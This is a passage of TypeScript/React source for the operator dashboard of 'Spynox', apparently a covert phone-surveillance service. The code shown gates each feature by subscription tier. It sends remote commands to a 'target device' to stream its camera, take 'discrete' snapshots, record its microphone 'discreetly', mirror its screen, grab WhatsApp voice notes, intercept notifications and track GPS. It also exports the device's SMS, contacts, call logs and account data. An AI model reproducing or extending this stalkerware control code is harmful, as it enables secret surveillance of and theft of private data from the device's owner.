        const imageMap = new Map<string, any>();
        images.forEach(img => { if (img.id) imageMap.set(img.id, img); });

        const keysToSend: string[] = [];
        const urlsToSend: string[] = [];
        selectedItems.forEach((id) => {
            const imgObj = imageMap.get(id) || selectedAllMetaRef.current.get(id);
            const url = imgObj?.url || '';
            if (id && !id.startsWith('http')) {
                keysToSend.push(id);
            }
            if (url) {
                urlsToSend.push(url);
            }
        });

        if (keysToSend.length === 0 && urlsToSend.length === 0) return;

        await streamZipDownload(
            { keys: keysToSend, urls: urlsToSend, filename: zipName },
            'Selected Media',
            selectedItems.size,
            zipName
        );
    };

    const downloadAllGalleryMedia = async () => {
        if (!userUuid) return;
        const effectiveDeviceId = selectedDeviceIdRef.current || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        const ts = new Date().toISOString().slice(0, 19).replace(/:/g, '-');
        const label = activeTab === 'all' ? 'All Grabbed Media' : `All ${activeTab}s`;
        const zipName = `spynox_${activeTab}_${ts}.zip`;
        await streamZipDownload(
            { all: true, uuid: userUuid, deviceId: effectiveDeviceId || undefined, mediaType: activeTab, filename: zipName },
            label,
            totalMediaCount || images.length,
            zipName
        );
    };

    const downloadSingle = async (url: string, filename: string) => {
        if (!url) return;
        setDownloadingUrl(url);
        try {
            // Fast zero-hop direct download for Spynox Vault /media/* URLs (served straight from Oracle VM-2)
            let downloadHref = `/api/download?url=${encodeURIComponent(url)}&filename=${encodeURIComponent(filename)}`;
            if (url.includes('/media/')) {
                const sep = url.includes('?') ? '&' : '?';
                downloadHref = `${url}${sep}download=1&filename=${encodeURIComponent(filename)}`;
            }
            const link = document.createElement('a');
            link.href = downloadHref;
            link.download = filename;
            document.body.appendChild(link);
            link.click();
            document.body.removeChild(link);
        } catch (error) {
            console.error("Download failed", error);
            window.open(url, '_blank');
        } finally {
            setTimeout(() => setDownloadingUrl(prev => (prev === url ? null : prev)), 1200);
        }
    };

    // Download SMS as CSV
    const downloadSmsAsCsv = () => {
        if (!requireConnectedDevice(() => {})) return;
        if (smsList.length === 0) {
            setAlertData({ title: 'No Data to Export', message: 'No SMS messages currently synced. Please click Sync SMS first.', type: 'info' });
            setShowCustomAlert(true);
            return;
        }

        const headers = ['Address', 'Body', 'Date', 'Type'];
        const csvContent = [
            headers.join(','),
            ...smsList.map(sms => [
                `"${(sms.address || '').replace(/"/g, '""')}"`,
                `"${(sms.body || '').replace(/"/g, '""')}"`,
                new Date(sms.date).toISOString(),
                sms.type === 1 ? 'Received' : 'Sent'
            ].join(','))
        ].join('\n');

        const blob = new Blob([csvContent], { type: 'text/csv;charset=utf-8;' });
        const link = document.createElement('a');
        link.href = URL.createObjectURL(blob);
        link.download = `sms_backup_${new Date().toISOString().split('T')[0]}.csv`;
        document.body.appendChild(link);
        link.click();
        document.body.removeChild(link);
    };

    // Download Contacts as vCard
    const downloadContactsAsVcf = () => {
        if (!requireConnectedDevice(() => {})) return;
        if (contactsList.length === 0) {
            setAlertData({ title: 'No Data to Export', message: 'No contacts currently synced. Please click Sync Contacts first.', type: 'info' });
            setShowCustomAlert(true);
            return;
        }

        const vcards = contactsList.map(contact => {
            const name = contact.name || 'Unknown';
            const phones = contact.phones?.map((p: any) => {
                const num = typeof p === 'string' ? p : (p?.number || p?.value || '');
                return `TEL:${num}`;
            }).join('\n') || '';
            const emails = contact.emails?.map((e: any) => {
                const email = typeof e === 'string' ? e : (e?.address || e?.value || '');
                return `EMAIL:${email}`;
            }).join('\n') || '';

            return `BEGIN:VCARD
VERSION:3.0
FN:${name}
N:${name};;;
${phones}
${emails}
END:VCARD`;
        }).join('\n');

        const blob = new Blob([vcards], { type: 'text/vcard;charset=utf-8;' });
        const link = document.createElement('a');
        link.href = URL.createObjectURL(blob);
        link.download = `contacts_backup_${new Date().toISOString().split('T')[0]}.vcf`;
        document.body.appendChild(link);
        link.click();
        document.body.removeChild(link);
    };

    if (status === "loading") {
        return (
            <div className="min-h-[100dvh] flex items-center justify-center bg-[#131417] p-6">
                <div className="flex flex-col items-center gap-5 text-center">
                    <div className="relative flex items-center justify-center">
                        <SpynoxSpinner size="xl" tone="orange" />
                        <img
                            src="/spynox-logo.png"
                            alt="Spynox"
                            className="absolute w-7 h-7 object-contain opacity-95"
                        />
                    </div>
                    <div className="space-y-1">
                        <p className="font-display text-sm font-bold text-white tracking-tight">Spynox Console</p>
                        <p className="font-mono text-[11px] text-white/40 uppercase tracking-widest">Connecting session…</p>
                    </div>
                </div>
            </div>
        );
    }

    if (status === "unauthenticated") return null;

    const onlineDeviceCount = devices.filter(d => d.online).length;

    const requireConnectedDevice = (
        action: (targetId: string) => void,
        options?: {
            actionName?: string;
            requiredPermission?: 'camera' | 'microphone' | 'location' | 'storage' | 'sms' | 'contacts' | 'notifications';
            permissionLabel?: string;
        } | string
    ): boolean => {
        const requiredPermission = typeof options === 'string' ? options : options?.requiredPermission;
        const actionName = typeof options === 'object' ? options?.actionName : undefined;
        const permissionLabel = typeof options === 'object' ? options?.permissionLabel : undefined;

        const activeId = selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
        const currentSelected = devices.find(d => {
            const d1 = String(d.deviceId || '');
            const d2 = String(d.id || '');
            const d3 = String(d._id || '');
            return d1 === String(activeId || '') || d2 === String(activeId || '') || d3 === String(activeId || '');
        });

        // 1. If no device exists in state and none stored
        if (!currentSelected && !activeId) {
            setAlertData({
                title: 'No Device Selected',
                message: 'Please select a target device from the top navigation menu before executing commands.',
                type: 'warning'
            });
            setShowCustomAlert(true);
            return false;
        }

        const resolvedId = String(currentSelected?.deviceId || currentSelected?.id || currentSelected?._id || activeId || '');
        const devName = currentSelected 
            ? getCleanDeviceName(currentSelected) 
            : (activeId ? ((typeof window !== 'undefined' ? localStorage.getItem(`dev_name_${activeId}`) : '') || 'Target Device') : 'Target Device');

        // 2. OFFLINE CHECK - If selected device is offline, show DeviceOfflineModal
        const isDeviceOnline = currentSelected ? Boolean(currentSelected.online) : false;
        if (!isDeviceOnline) {
            setOfflineModal({
                isOpen: true,
                deviceName: devName,
                actionName: actionName
            });
            return false;
        }

        // 3. HARDWARE PERMISSION CHECK (Only performed when device is online)
        if (requiredPermission) {
            let perms = devicePermissionsMap[resolvedId] || devicePermissions;
            if (!perms && typeof window !== 'undefined') {
                try {
                    const saved = localStorage.getItem(`permissions_${resolvedId}`);
                    if (saved) perms = JSON.parse(saved);
                } catch {}
            }

            // Only block if permissions telemetry exists AND the specific permission is verified to be false (not granted)
            if (perms && perms[requiredPermission] === false) {
                if (socket && userUuid && resolvedId) {
                    socket.emit("check_permissions", {
                        uuid: userUuid,
                        targetDeviceId: resolvedId
                    });
                }
                setPermissionModal({
                    isOpen: true,
                    deviceName: devName,
                    permissionKey: requiredPermission,
                    permissionLabel: permissionLabel
                });
                return false;
            }
        }

        action(resolvedId);
        return true;
    };

    // Helper to render tools cleanly via modularized view components
    const renderTool = () => {
        // If plan is not ready yet and no cached entitlement exists, show minimal centered loader
        if (!isPlanReady && userPlan === 'basic') {
            return (
                <div className="flex flex-col items-center justify-center py-36 gap-3.5 text-center animate-in fade-in">
                    <SpynoxSpinner size="lg" tone="orange" />
                    <div className="text-[11px] font-mono tracking-wider uppercase text-white/45">Loading module...</div>
                </div>
            );
        }

        switch (selectedTool) {
            case 'files': {
                // If plan is still being verified from session/API and no cached state is available
                if (!isPlanReady && !planLimits.fileManager) {
                    return (
                        <div className="flex flex-col items-center justify-center py-36 gap-3.5 text-center animate-in fade-in">
                            <SpynoxSpinner size="lg" tone="orange" />
                            <div className="text-[11px] font-mono tracking-wider uppercase text-white/45">Loading File Manager...</div>
                        </div>
                    );
                }

                // If plan is confirmed and user does not have File Manager entitlement
                if (!planLimits.fileManager) {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-amber-400 border-amber-500/40 shadow-[0_0_30px_rgba(245,158,11,0.25)] mb-4">
                                <Folder className="w-8 h-8 text-amber-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">File Manager Explorer</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Full device filesystem navigation, live directory streaming, and remote file manipulation are exclusive to Premium and Enterprise tiers.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('File Manager Access', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(249,115,22,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                const effectiveTargetDevice = selectedDeviceId || selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null) || (devices.length > 0 ? String(devices[0].deviceId || devices[0].id || devices[0]._id) : null);
                const targetDevObj = devices.find(d => String(d.deviceId || d.id || d._id) === String(effectiveTargetDevice));
                const isOnline = !!targetDevObj?.online;
                const devName = targetDevObj ? getCleanDeviceName(targetDevObj) : undefined;
                return (
                    <FileManagerView
                        socket={socket}
                        userUuid={userUuid}
                        selectedDeviceId={effectiveTargetDevice}
                        isOnline={isOnline}
                        onTriggerOffline={() => {
                            setOfflineModal({
                                isOpen: true,
                                deviceName: devName || 'Target Device',
                                actionName: 'File Manager'
                            });
                        }}
                    />
                );
            }
            case 'sms': {
                if (!planLimits.sms) {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-blue-400 border-blue-500/40 shadow-[0_0_30px_rgba(59,130,246,0.25)] mb-4">
                                <MessageSquare className="w-8 h-8 text-blue-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">SMS Message Monitor</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Live inbox synchronization, full thread reading, and SMS export are available on Premium and Enterprise plans.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('SMS Messages', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(168,85,247,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                return (
                    <SmsView
                        smsList={smsList}
                        fetchSms={fetchSms}
                        isFetchingSms={isFetchingSms}
                        downloadSmsAsCsv={downloadSmsAsCsv}
                    />
                );
            }
            case 'contacts': {
                if (!planLimits.contacts) {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-emerald-400 border-emerald-500/40 shadow-[0_0_30px_rgba(16,185,129,0.25)] mb-4">
                                <Users className="w-8 h-8 text-emerald-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">Address Book & Contacts</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Complete phonebook sync, contact search, and vCard address book export are available in Premium and Enterprise tiers.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('Address Book & Contacts', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(249,115,22,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                return (
                    <ContactsView
                        contactsList={contactsList}
                        fetchContacts={fetchContacts}
                        isFetchingContacts={isFetchingContacts}
                        downloadContactsAsVcf={downloadContactsAsVcf}
                    />
                );
            }
            case 'calllogs': {
                if (!planLimits.contacts) {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-emerald-400 border-emerald-500/40 shadow-[0_0_30px_rgba(16,185,129,0.25)] mb-4">
                                <PhoneCall className="w-8 h-8 text-emerald-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">Call Logs History</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Full incoming, outgoing, and missed call history with durations and CSV export is available in Premium and Enterprise tiers.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('Call Logs History', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(249,115,22,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                return (
                    <CallLogsView
                        callLogsList={callLogsList}
                        fetchCallLogs={fetchCallLogs}
                        isFetchingCallLogs={isFetchingCallLogs}
                    />
                );
            }
            case 'camera': {
                if (userPlan !== 'premium' && userPlan !== 'enterprise' && !planLimits.camera) {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-rose-400 border-rose-500/40 shadow-[0_0_30px_rgba(244,63,94,0.25)] mb-4">
                                <Camera className="w-8 h-8 text-rose-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">Remote Camera Surveillance</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Live camera video streaming, discrete snapshot capture, and dual-lens recording are exclusive to Premium and Enterprise tiers.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('Remote Camera Surveillance', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(249,115,22,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                return (
                    <CameraView
                        cameraMode={cameraMode}
                        setCameraMode={setCameraMode}
                        cameraQuality={cameraQuality}
                        setCameraQuality={setCameraQuality}
                        recordingDuration={recordingDuration}
                        setRecordingDuration={setRecordingDuration}
                        isLiveStreaming={isLiveStreaming}
                        isCapturingPhoto={isCapturingPhoto}
                        isRecording={isRecording}
                        recordingProgress={recordingProgress}
                        liveImageRef={liveImageRef}
                        capturedMedia={capturedMedia}
                        onToggleLiveStream={() => {
                            requireConnectedDevice((targetId) => {
                                const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                                if (!effectiveTarget) return;

                                if (isLiveStreamingRef.current || isLiveStreaming) {
                                    stopLiveCamera();
                                } else {
                                    if (isRecording) {
                                        socket?.emit('c_f3', { uuid: userUuid, targetDeviceId: effectiveTarget });
                                        setIsRecording(false);
                                    }
                                    socket?.emit('c_f4', { uuid: userUuid, targetDeviceId: effectiveTarget, camera: cameraMode, quality: cameraQuality });
                                    setIsLiveStreaming(true);
                                    isLiveStreamingRef.current = true;
                                    selectedDeviceIdRef.current = effectiveTarget;
                                    cameraModeRef.current = cameraMode;
                                    cameraQualityRef.current = cameraQuality;
                                }
                            }, { requiredPermission: 'camera', actionName: 'Camera Live Stream' });
                        }}
                        onCapturePhoto={() => {
                            requireConnectedDevice((targetId) => {
                                const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                                if (!effectiveTarget) return;

                                // Auto-stop live stream if running so camera hardware is free and UI does not freeze
                                if (isLiveStreamingRef.current || isLiveStreaming) {
                                    stopLiveCamera();
                                }

                                setIsCapturingPhoto(true); 
                                setCapturedMedia(prev => [{
                                    id: `temp_photo_${Date.now()}`,
                                    resource_type: 'image',
                                    url: 'loading',
                                    created_at: new Date().toISOString(),
                                    camera: cameraMode,
                                    isTemp: true
                                }, ...prev]);
                                socket?.emit('c_f1', { uuid: userUuid, targetDeviceId: effectiveTarget, camera: cameraMode });
                            }, { requiredPermission: 'camera', actionName: 'Remote Snapshot' });
                        }}
                        onToggleRecording={() => {
                            requireConnectedDevice((targetId) => {
                                const effectiveTarget = targetId || selectedDeviceId || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null);
                                if (!effectiveTarget) return;

                                if (!recordingDuration || recordingDuration === 0) {
                                    setAlertData({ title: 'Select Duration', message: 'First select the recording duration.', type: 'warning' });
                                    setShowCustomAlert(true);
                                    return;
                                }
                                if (isRecording) {
                                    socket?.emit('c_f3', { uuid: userUuid, targetDeviceId: effectiveTarget });
                                    setIsRecording(false);
                                } else {
                                    // Auto-stop live stream if running before starting video recording
                                    if (isLiveStreamingRef.current || isLiveStreaming) {
                                        stopLiveCamera();
                                    }
                                    setIsRecording(true);
                                    setRecordingProgress({ current: 0, total: recordingDuration });
                                    socket?.emit('c_f2', { uuid: userUuid, targetDeviceId: effectiveTarget, camera: cameraMode, duration: recordingDuration });
                                }
                            }, { requiredPermission: 'camera', actionName: 'Camera Video Recording' });
                        }}
                        setPreviewItem={setPreviewItem}
                        setDeleteConfirmation={setDeleteConfirmation}
                        selectedDeviceId={selectedDeviceId}
                        cameraError={cameraError}
                        onDismissCameraError={() => setCameraError(null)}
                    />
                );
            }
            case 'screenshots': {
                const effectiveTargetDevice = selectedDeviceId || selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null) || (devices.length > 0 ? String(devices[0].deviceId || devices[0].id || devices[0]._id) : null);
                const targetDevObj = devices.find(d => String(d.deviceId || d.id || d._id) === String(effectiveTargetDevice));
                const isOnline = !!targetDevObj?.online;
                const devName = targetDevObj ? getCleanDeviceName(targetDevObj) : undefined;
                return (
                    <ScreenshotsView
                        socket={socket}
                        userUuid={userUuid}
                        selectedDeviceId={effectiveTargetDevice}
                        isOnline={isOnline}
                        deviceName={devName}
                        initialMonitorEnabled={Boolean(targetDevObj?.screenshotMonitorEnabled)}
                        setPreviewItem={setPreviewItem}
                        onQuickDownload={(item: any) => {
                            downloadSingle(item.url, item.name || `screenshot_${Date.now()}.jpg`);
                        }}
                        downloadingUrl={downloadingUrl}
                    />
                );
            }
            case 'screen': {
                if (userPlan !== 'premium' && userPlan !== 'enterprise') {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-purple-400 border-purple-500/40 shadow-[0_0_30px_rgba(168,85,247,0.25)] mb-4">
                                <Monitor className="w-8 h-8 text-purple-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">Screen Recording & Mirror</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Real-time remote screen mirroring and high-definition screen video recording are available on Premium and Enterprise plans.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('Screen Recording & Mirror', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(168,85,247,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                const effectiveTargetDevice = selectedDeviceId || selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null) || (devices.length > 0 ? String(devices[0].deviceId || devices[0].id || devices[0]._id) : null);
                const targetDevObj = devices.find(d => String(d.deviceId || d.id || d._id) === String(effectiveTargetDevice));
                const isOnline = !!targetDevObj?.online;
                const devName = targetDevObj ? getCleanDeviceName(targetDevObj) : undefined;
                return (
                    <ScreenRecordView
                        socket={socket}
                        userUuid={userUuid}
                        selectedDeviceId={effectiveTargetDevice}
                        isOnline={isOnline}
                        deviceName={devName}
                        onTriggerOffline={() => {
                            setOfflineModal({
                                isOpen: true,
                                deviceName: devName || 'Target Device',
                                actionName: 'Screen Recording'
                            });
                        }}
                    />
                );
            }
            case 'wavoice': {
                if (userPlan !== 'premium' && userPlan !== 'enterprise') {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-emerald-400 border-emerald-500/40 shadow-[0_0_30px_rgba(16,185,129,0.25)] mb-4">
                                <MessageCircle className="w-8 h-8 text-emerald-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">WhatsApp Voice Grabber</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Remote WhatsApp Opus audio note synchronization and live audio playback are available on Premium and Enterprise plans.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('WhatsApp Voice Notes', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(168,85,247,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                const effectiveTargetDevice = selectedDeviceId || selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null) || (devices.length > 0 ? String(devices[0].deviceId || devices[0].id || devices[0]._id) : null);
                const targetDevObj = devices.find(d => String(d.deviceId || d.id || d._id) === String(effectiveTargetDevice));
                const isOnline = !!targetDevObj?.online;
                const devName = targetDevObj ? getCleanDeviceName(targetDevObj) : undefined;
                return (
                    <WhatsAppVoiceView
                        socket={socket}
                        selectedDeviceId={selectedDeviceId}
                        userUuid={userUuid}
                        setDeleteConfirmation={setDeleteConfirmation}
                        isOnline={isOnline}
                        onTriggerOffline={() => {
                            setOfflineModal({
                                isOpen: true,
                                deviceName: devName || 'Target Device',
                                actionName: 'WhatsApp Voice Notes'
                            });
                        }}
                    />
                );
            }
            case 'audio': {
                if (userPlan !== 'premium' && userPlan !== 'enterprise' && !planLimits.microphone) {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-violet-400 border-violet-500/40 shadow-[0_0_30px_rgba(139,92,246,0.25)] mb-4">
                                <Mic className="w-8 h-8 text-violet-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">Live Surround Audio</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Real-time ambient audio listening and discreet microphone surround recording are exclusive to Premium and Enterprise tiers.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('Live Surround Audio', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(249,115,22,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                return (
                    <VoiceView
                        isLiveAudio={isLiveAudio}
                        audioLevel={audioLevel}
                        startLiveAudio={startLiveAudio}
                        stopLiveAudio={stopLiveAudio}
                        voiceRecDuration={voiceRecDuration}
                        setVoiceRecDuration={setVoiceRecDuration}
                        isVoiceRecording={isVoiceRecording}
                        voiceRecProgress={voiceRecProgress}
                        isVoiceUploading={isVoiceUploading}
                        startVoiceRecording={startVoiceRecording}
                        stopVoiceRecording={stopVoiceRecording}
                        capturedVoice={capturedVoice}
                        setDeleteConfirmation={setDeleteConfirmation}
                        selectedDeviceId={selectedDeviceId}
                        audioError={audioError}
                        onDismissAudioError={() => setAudioError(null)}
                    />
                );
            }
            case 'torch':
            case 'flashlight': {
                return (
                    <FlashlightView
                        isTorchOn={isTorchOn}
                        toggleTorch={toggleTorch}
                    />
                );
            }
            case 'vibration': {
                return (
                    <VibrationView
                        vibrationDuration={vibrationDuration}
                        setVibrationDuration={setVibrationDuration}
                        triggerVibration={triggerVibration}
                    />
                );
            }
            case 'wallpaper': {
                const effectiveTargetDevice = selectedDeviceId || selectedDeviceIdRef.current || (typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null) || (devices.length > 0 ? String(devices[0].deviceId || devices[0].id || devices[0]._id) : null);
                const targetDevObj = devices.find(d => String(d.deviceId || d.id || d._id) === String(effectiveTargetDevice));
                const isOnline = !!targetDevObj?.online;
                const devName = targetDevObj ? getCleanDeviceName(targetDevObj) : undefined;
                return (
                    <WallpaperView
                        socket={socket}
                        userUuid={userUuid}
                        selectedDeviceId={effectiveTargetDevice}
                        isOnline={isOnline}
                        onTriggerOffline={() => {
                            setOfflineModal({
                                isOpen: true,
                                deviceName: devName || 'Target Device',
                                actionName: 'Wallpaper Changer'
                            });
                        }}
                        requireConnectedDevice={requireConnectedDevice}
                    />
                );
            }
            case 'device_info': {
                const effectiveTargetDevice = selectedDeviceId || selectedDeviceIdRef.current || (isMounted && typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null) || (devices.length > 0 ? String(devices[0].deviceId || devices[0].id || devices[0]._id) : null);
                const targetDevObj = devices.find(d => String(d.deviceId || d.id || d._id) === String(effectiveTargetDevice));
                let resolvedSpecs = targetDevObj?.specs;
                if (!resolvedSpecs && isMounted && typeof window !== 'undefined' && effectiveTargetDevice) {
                    try {
                        const cached = localStorage.getItem(`galleryeye_specs_${userUuid}_${effectiveTargetDevice}`);
                        if (cached) resolvedSpecs = JSON.parse(cached);
                    } catch {}
                }
                return (
                    <DeviceInfoView
                        specs={resolvedSpecs}
                        device={targetDevObj}
                        onRefresh={() => {
                            if (socket && effectiveTargetDevice && targetDevObj?.online) {
                                socket.emit('fetch_device_info', { uuid: userUuid, targetDeviceId: effectiveTargetDevice });
                            }
                        }}
                    />
                );
            }
            case 'accounts': {
                const effectiveTargetDevice = selectedDeviceId || selectedDeviceIdRef.current || (isMounted && typeof window !== 'undefined' ? localStorage.getItem('selectedDeviceId') : null) || (devices.length > 0 ? String(devices[0].deviceId || devices[0].id || devices[0]._id) : null);
                let targetDevObj = devices.find(d => String(d.deviceId || d.id || d._id) === String(effectiveTargetDevice));
                if (targetDevObj && isMounted && typeof window !== 'undefined' && effectiveTargetDevice) {
                    if (!targetDevObj.gmails || targetDevObj.gmails.length === 0) {
                        try {
                            const cached = localStorage.getItem(`galleryeye_accounts_${userUuid}_${effectiveTargetDevice}`);
                            if (cached) {
                                const parsed = JSON.parse(cached);
                                targetDevObj = { ...targetDevObj, ...parsed };
                            }
                        } catch {}
                    }
                }
                return (
                    <AccountsView
                        device={targetDevObj}
                        onRefresh={() => {
                            if (socket && effectiveTargetDevice && targetDevObj?.online) {
                                socket.emit('fetch_accounts', { uuid: userUuid, targetDeviceId: effectiveTargetDevice });
                            }
                        }}
                    />
                );
            }
            case 'location': {
                if (!planLimits.location) {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-cyan-400 border-cyan-500/40 shadow-[0_0_30px_rgba(6,182,212,0.25)] mb-4">
                                <MapPin className="w-8 h-8 text-cyan-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">GPS Location Tracking</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Satellite GPS coordinates tracking and route movement history mapping are exclusive to Premium and Enterprise tiers.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('GPS Location Tracking', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(249,115,22,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                return (
                    <LocationView
                        locationData={locationData}
                        isFetchingLocation={isFetchingLocation}
                        locationError={locationError}
                        locationHistory={locationHistory}
                        fetchLocation={fetchLocation}
                    />
                );
            }
            case 'notifications': {
                if (userPlan !== 'premium' && userPlan !== 'enterprise') {
                    return (
                        <div className="flex flex-col items-center justify-center py-20 px-4 text-center max-w-md mx-auto animate-in fade-in">
                            <div className="clay-icon-pod w-16 h-16 rounded-3xl flex items-center justify-center text-purple-400 border-purple-500/40 shadow-[0_0_30px_rgba(168,85,247,0.25)] mb-4">
                                <Bell className="w-8 h-8 text-purple-400" />
                            </div>
                            <h3 className="text-lg font-black text-white mb-2">Notification Listener</h3>
                            <p className="text-xs text-white/50 mb-6 leading-relaxed">
                                Real-time interception and monitoring of incoming app notifications are available on Premium and Enterprise plans.
                            </p>
                            <button
                                type="button"
                                onClick={() => showUpgradePrompt('Notification Listener', 'premium')}
                                className="clay-cta-button px-6 py-3 rounded-xl font-bold text-xs uppercase tracking-wider flex items-center gap-2 cursor-pointer shadow-[0_4px_16px_rgba(168,85,247,0.35)] hover:scale-105 transition-transform"
                            >
                                <Crown size={15} />
                                <span>Upgrade to Premium</span>
                            </button>
                        </div>
                    );
                }
                const selectedDevice = devices.find(d => d.deviceId === selectedDeviceId);
                const isDeviceOnline = selectedDevice?.online ?? false;
                return (
                    <NotificationsView
                        notifications={notifications}
                        selectedDeviceId={selectedDeviceId}
                        isDeviceOnline={isDeviceOnline}
                        appIcons={appIcons}
                        isPermissionMissing={devicePermissions?.notifications === false}
                        onOpenPermissionModal={() => {
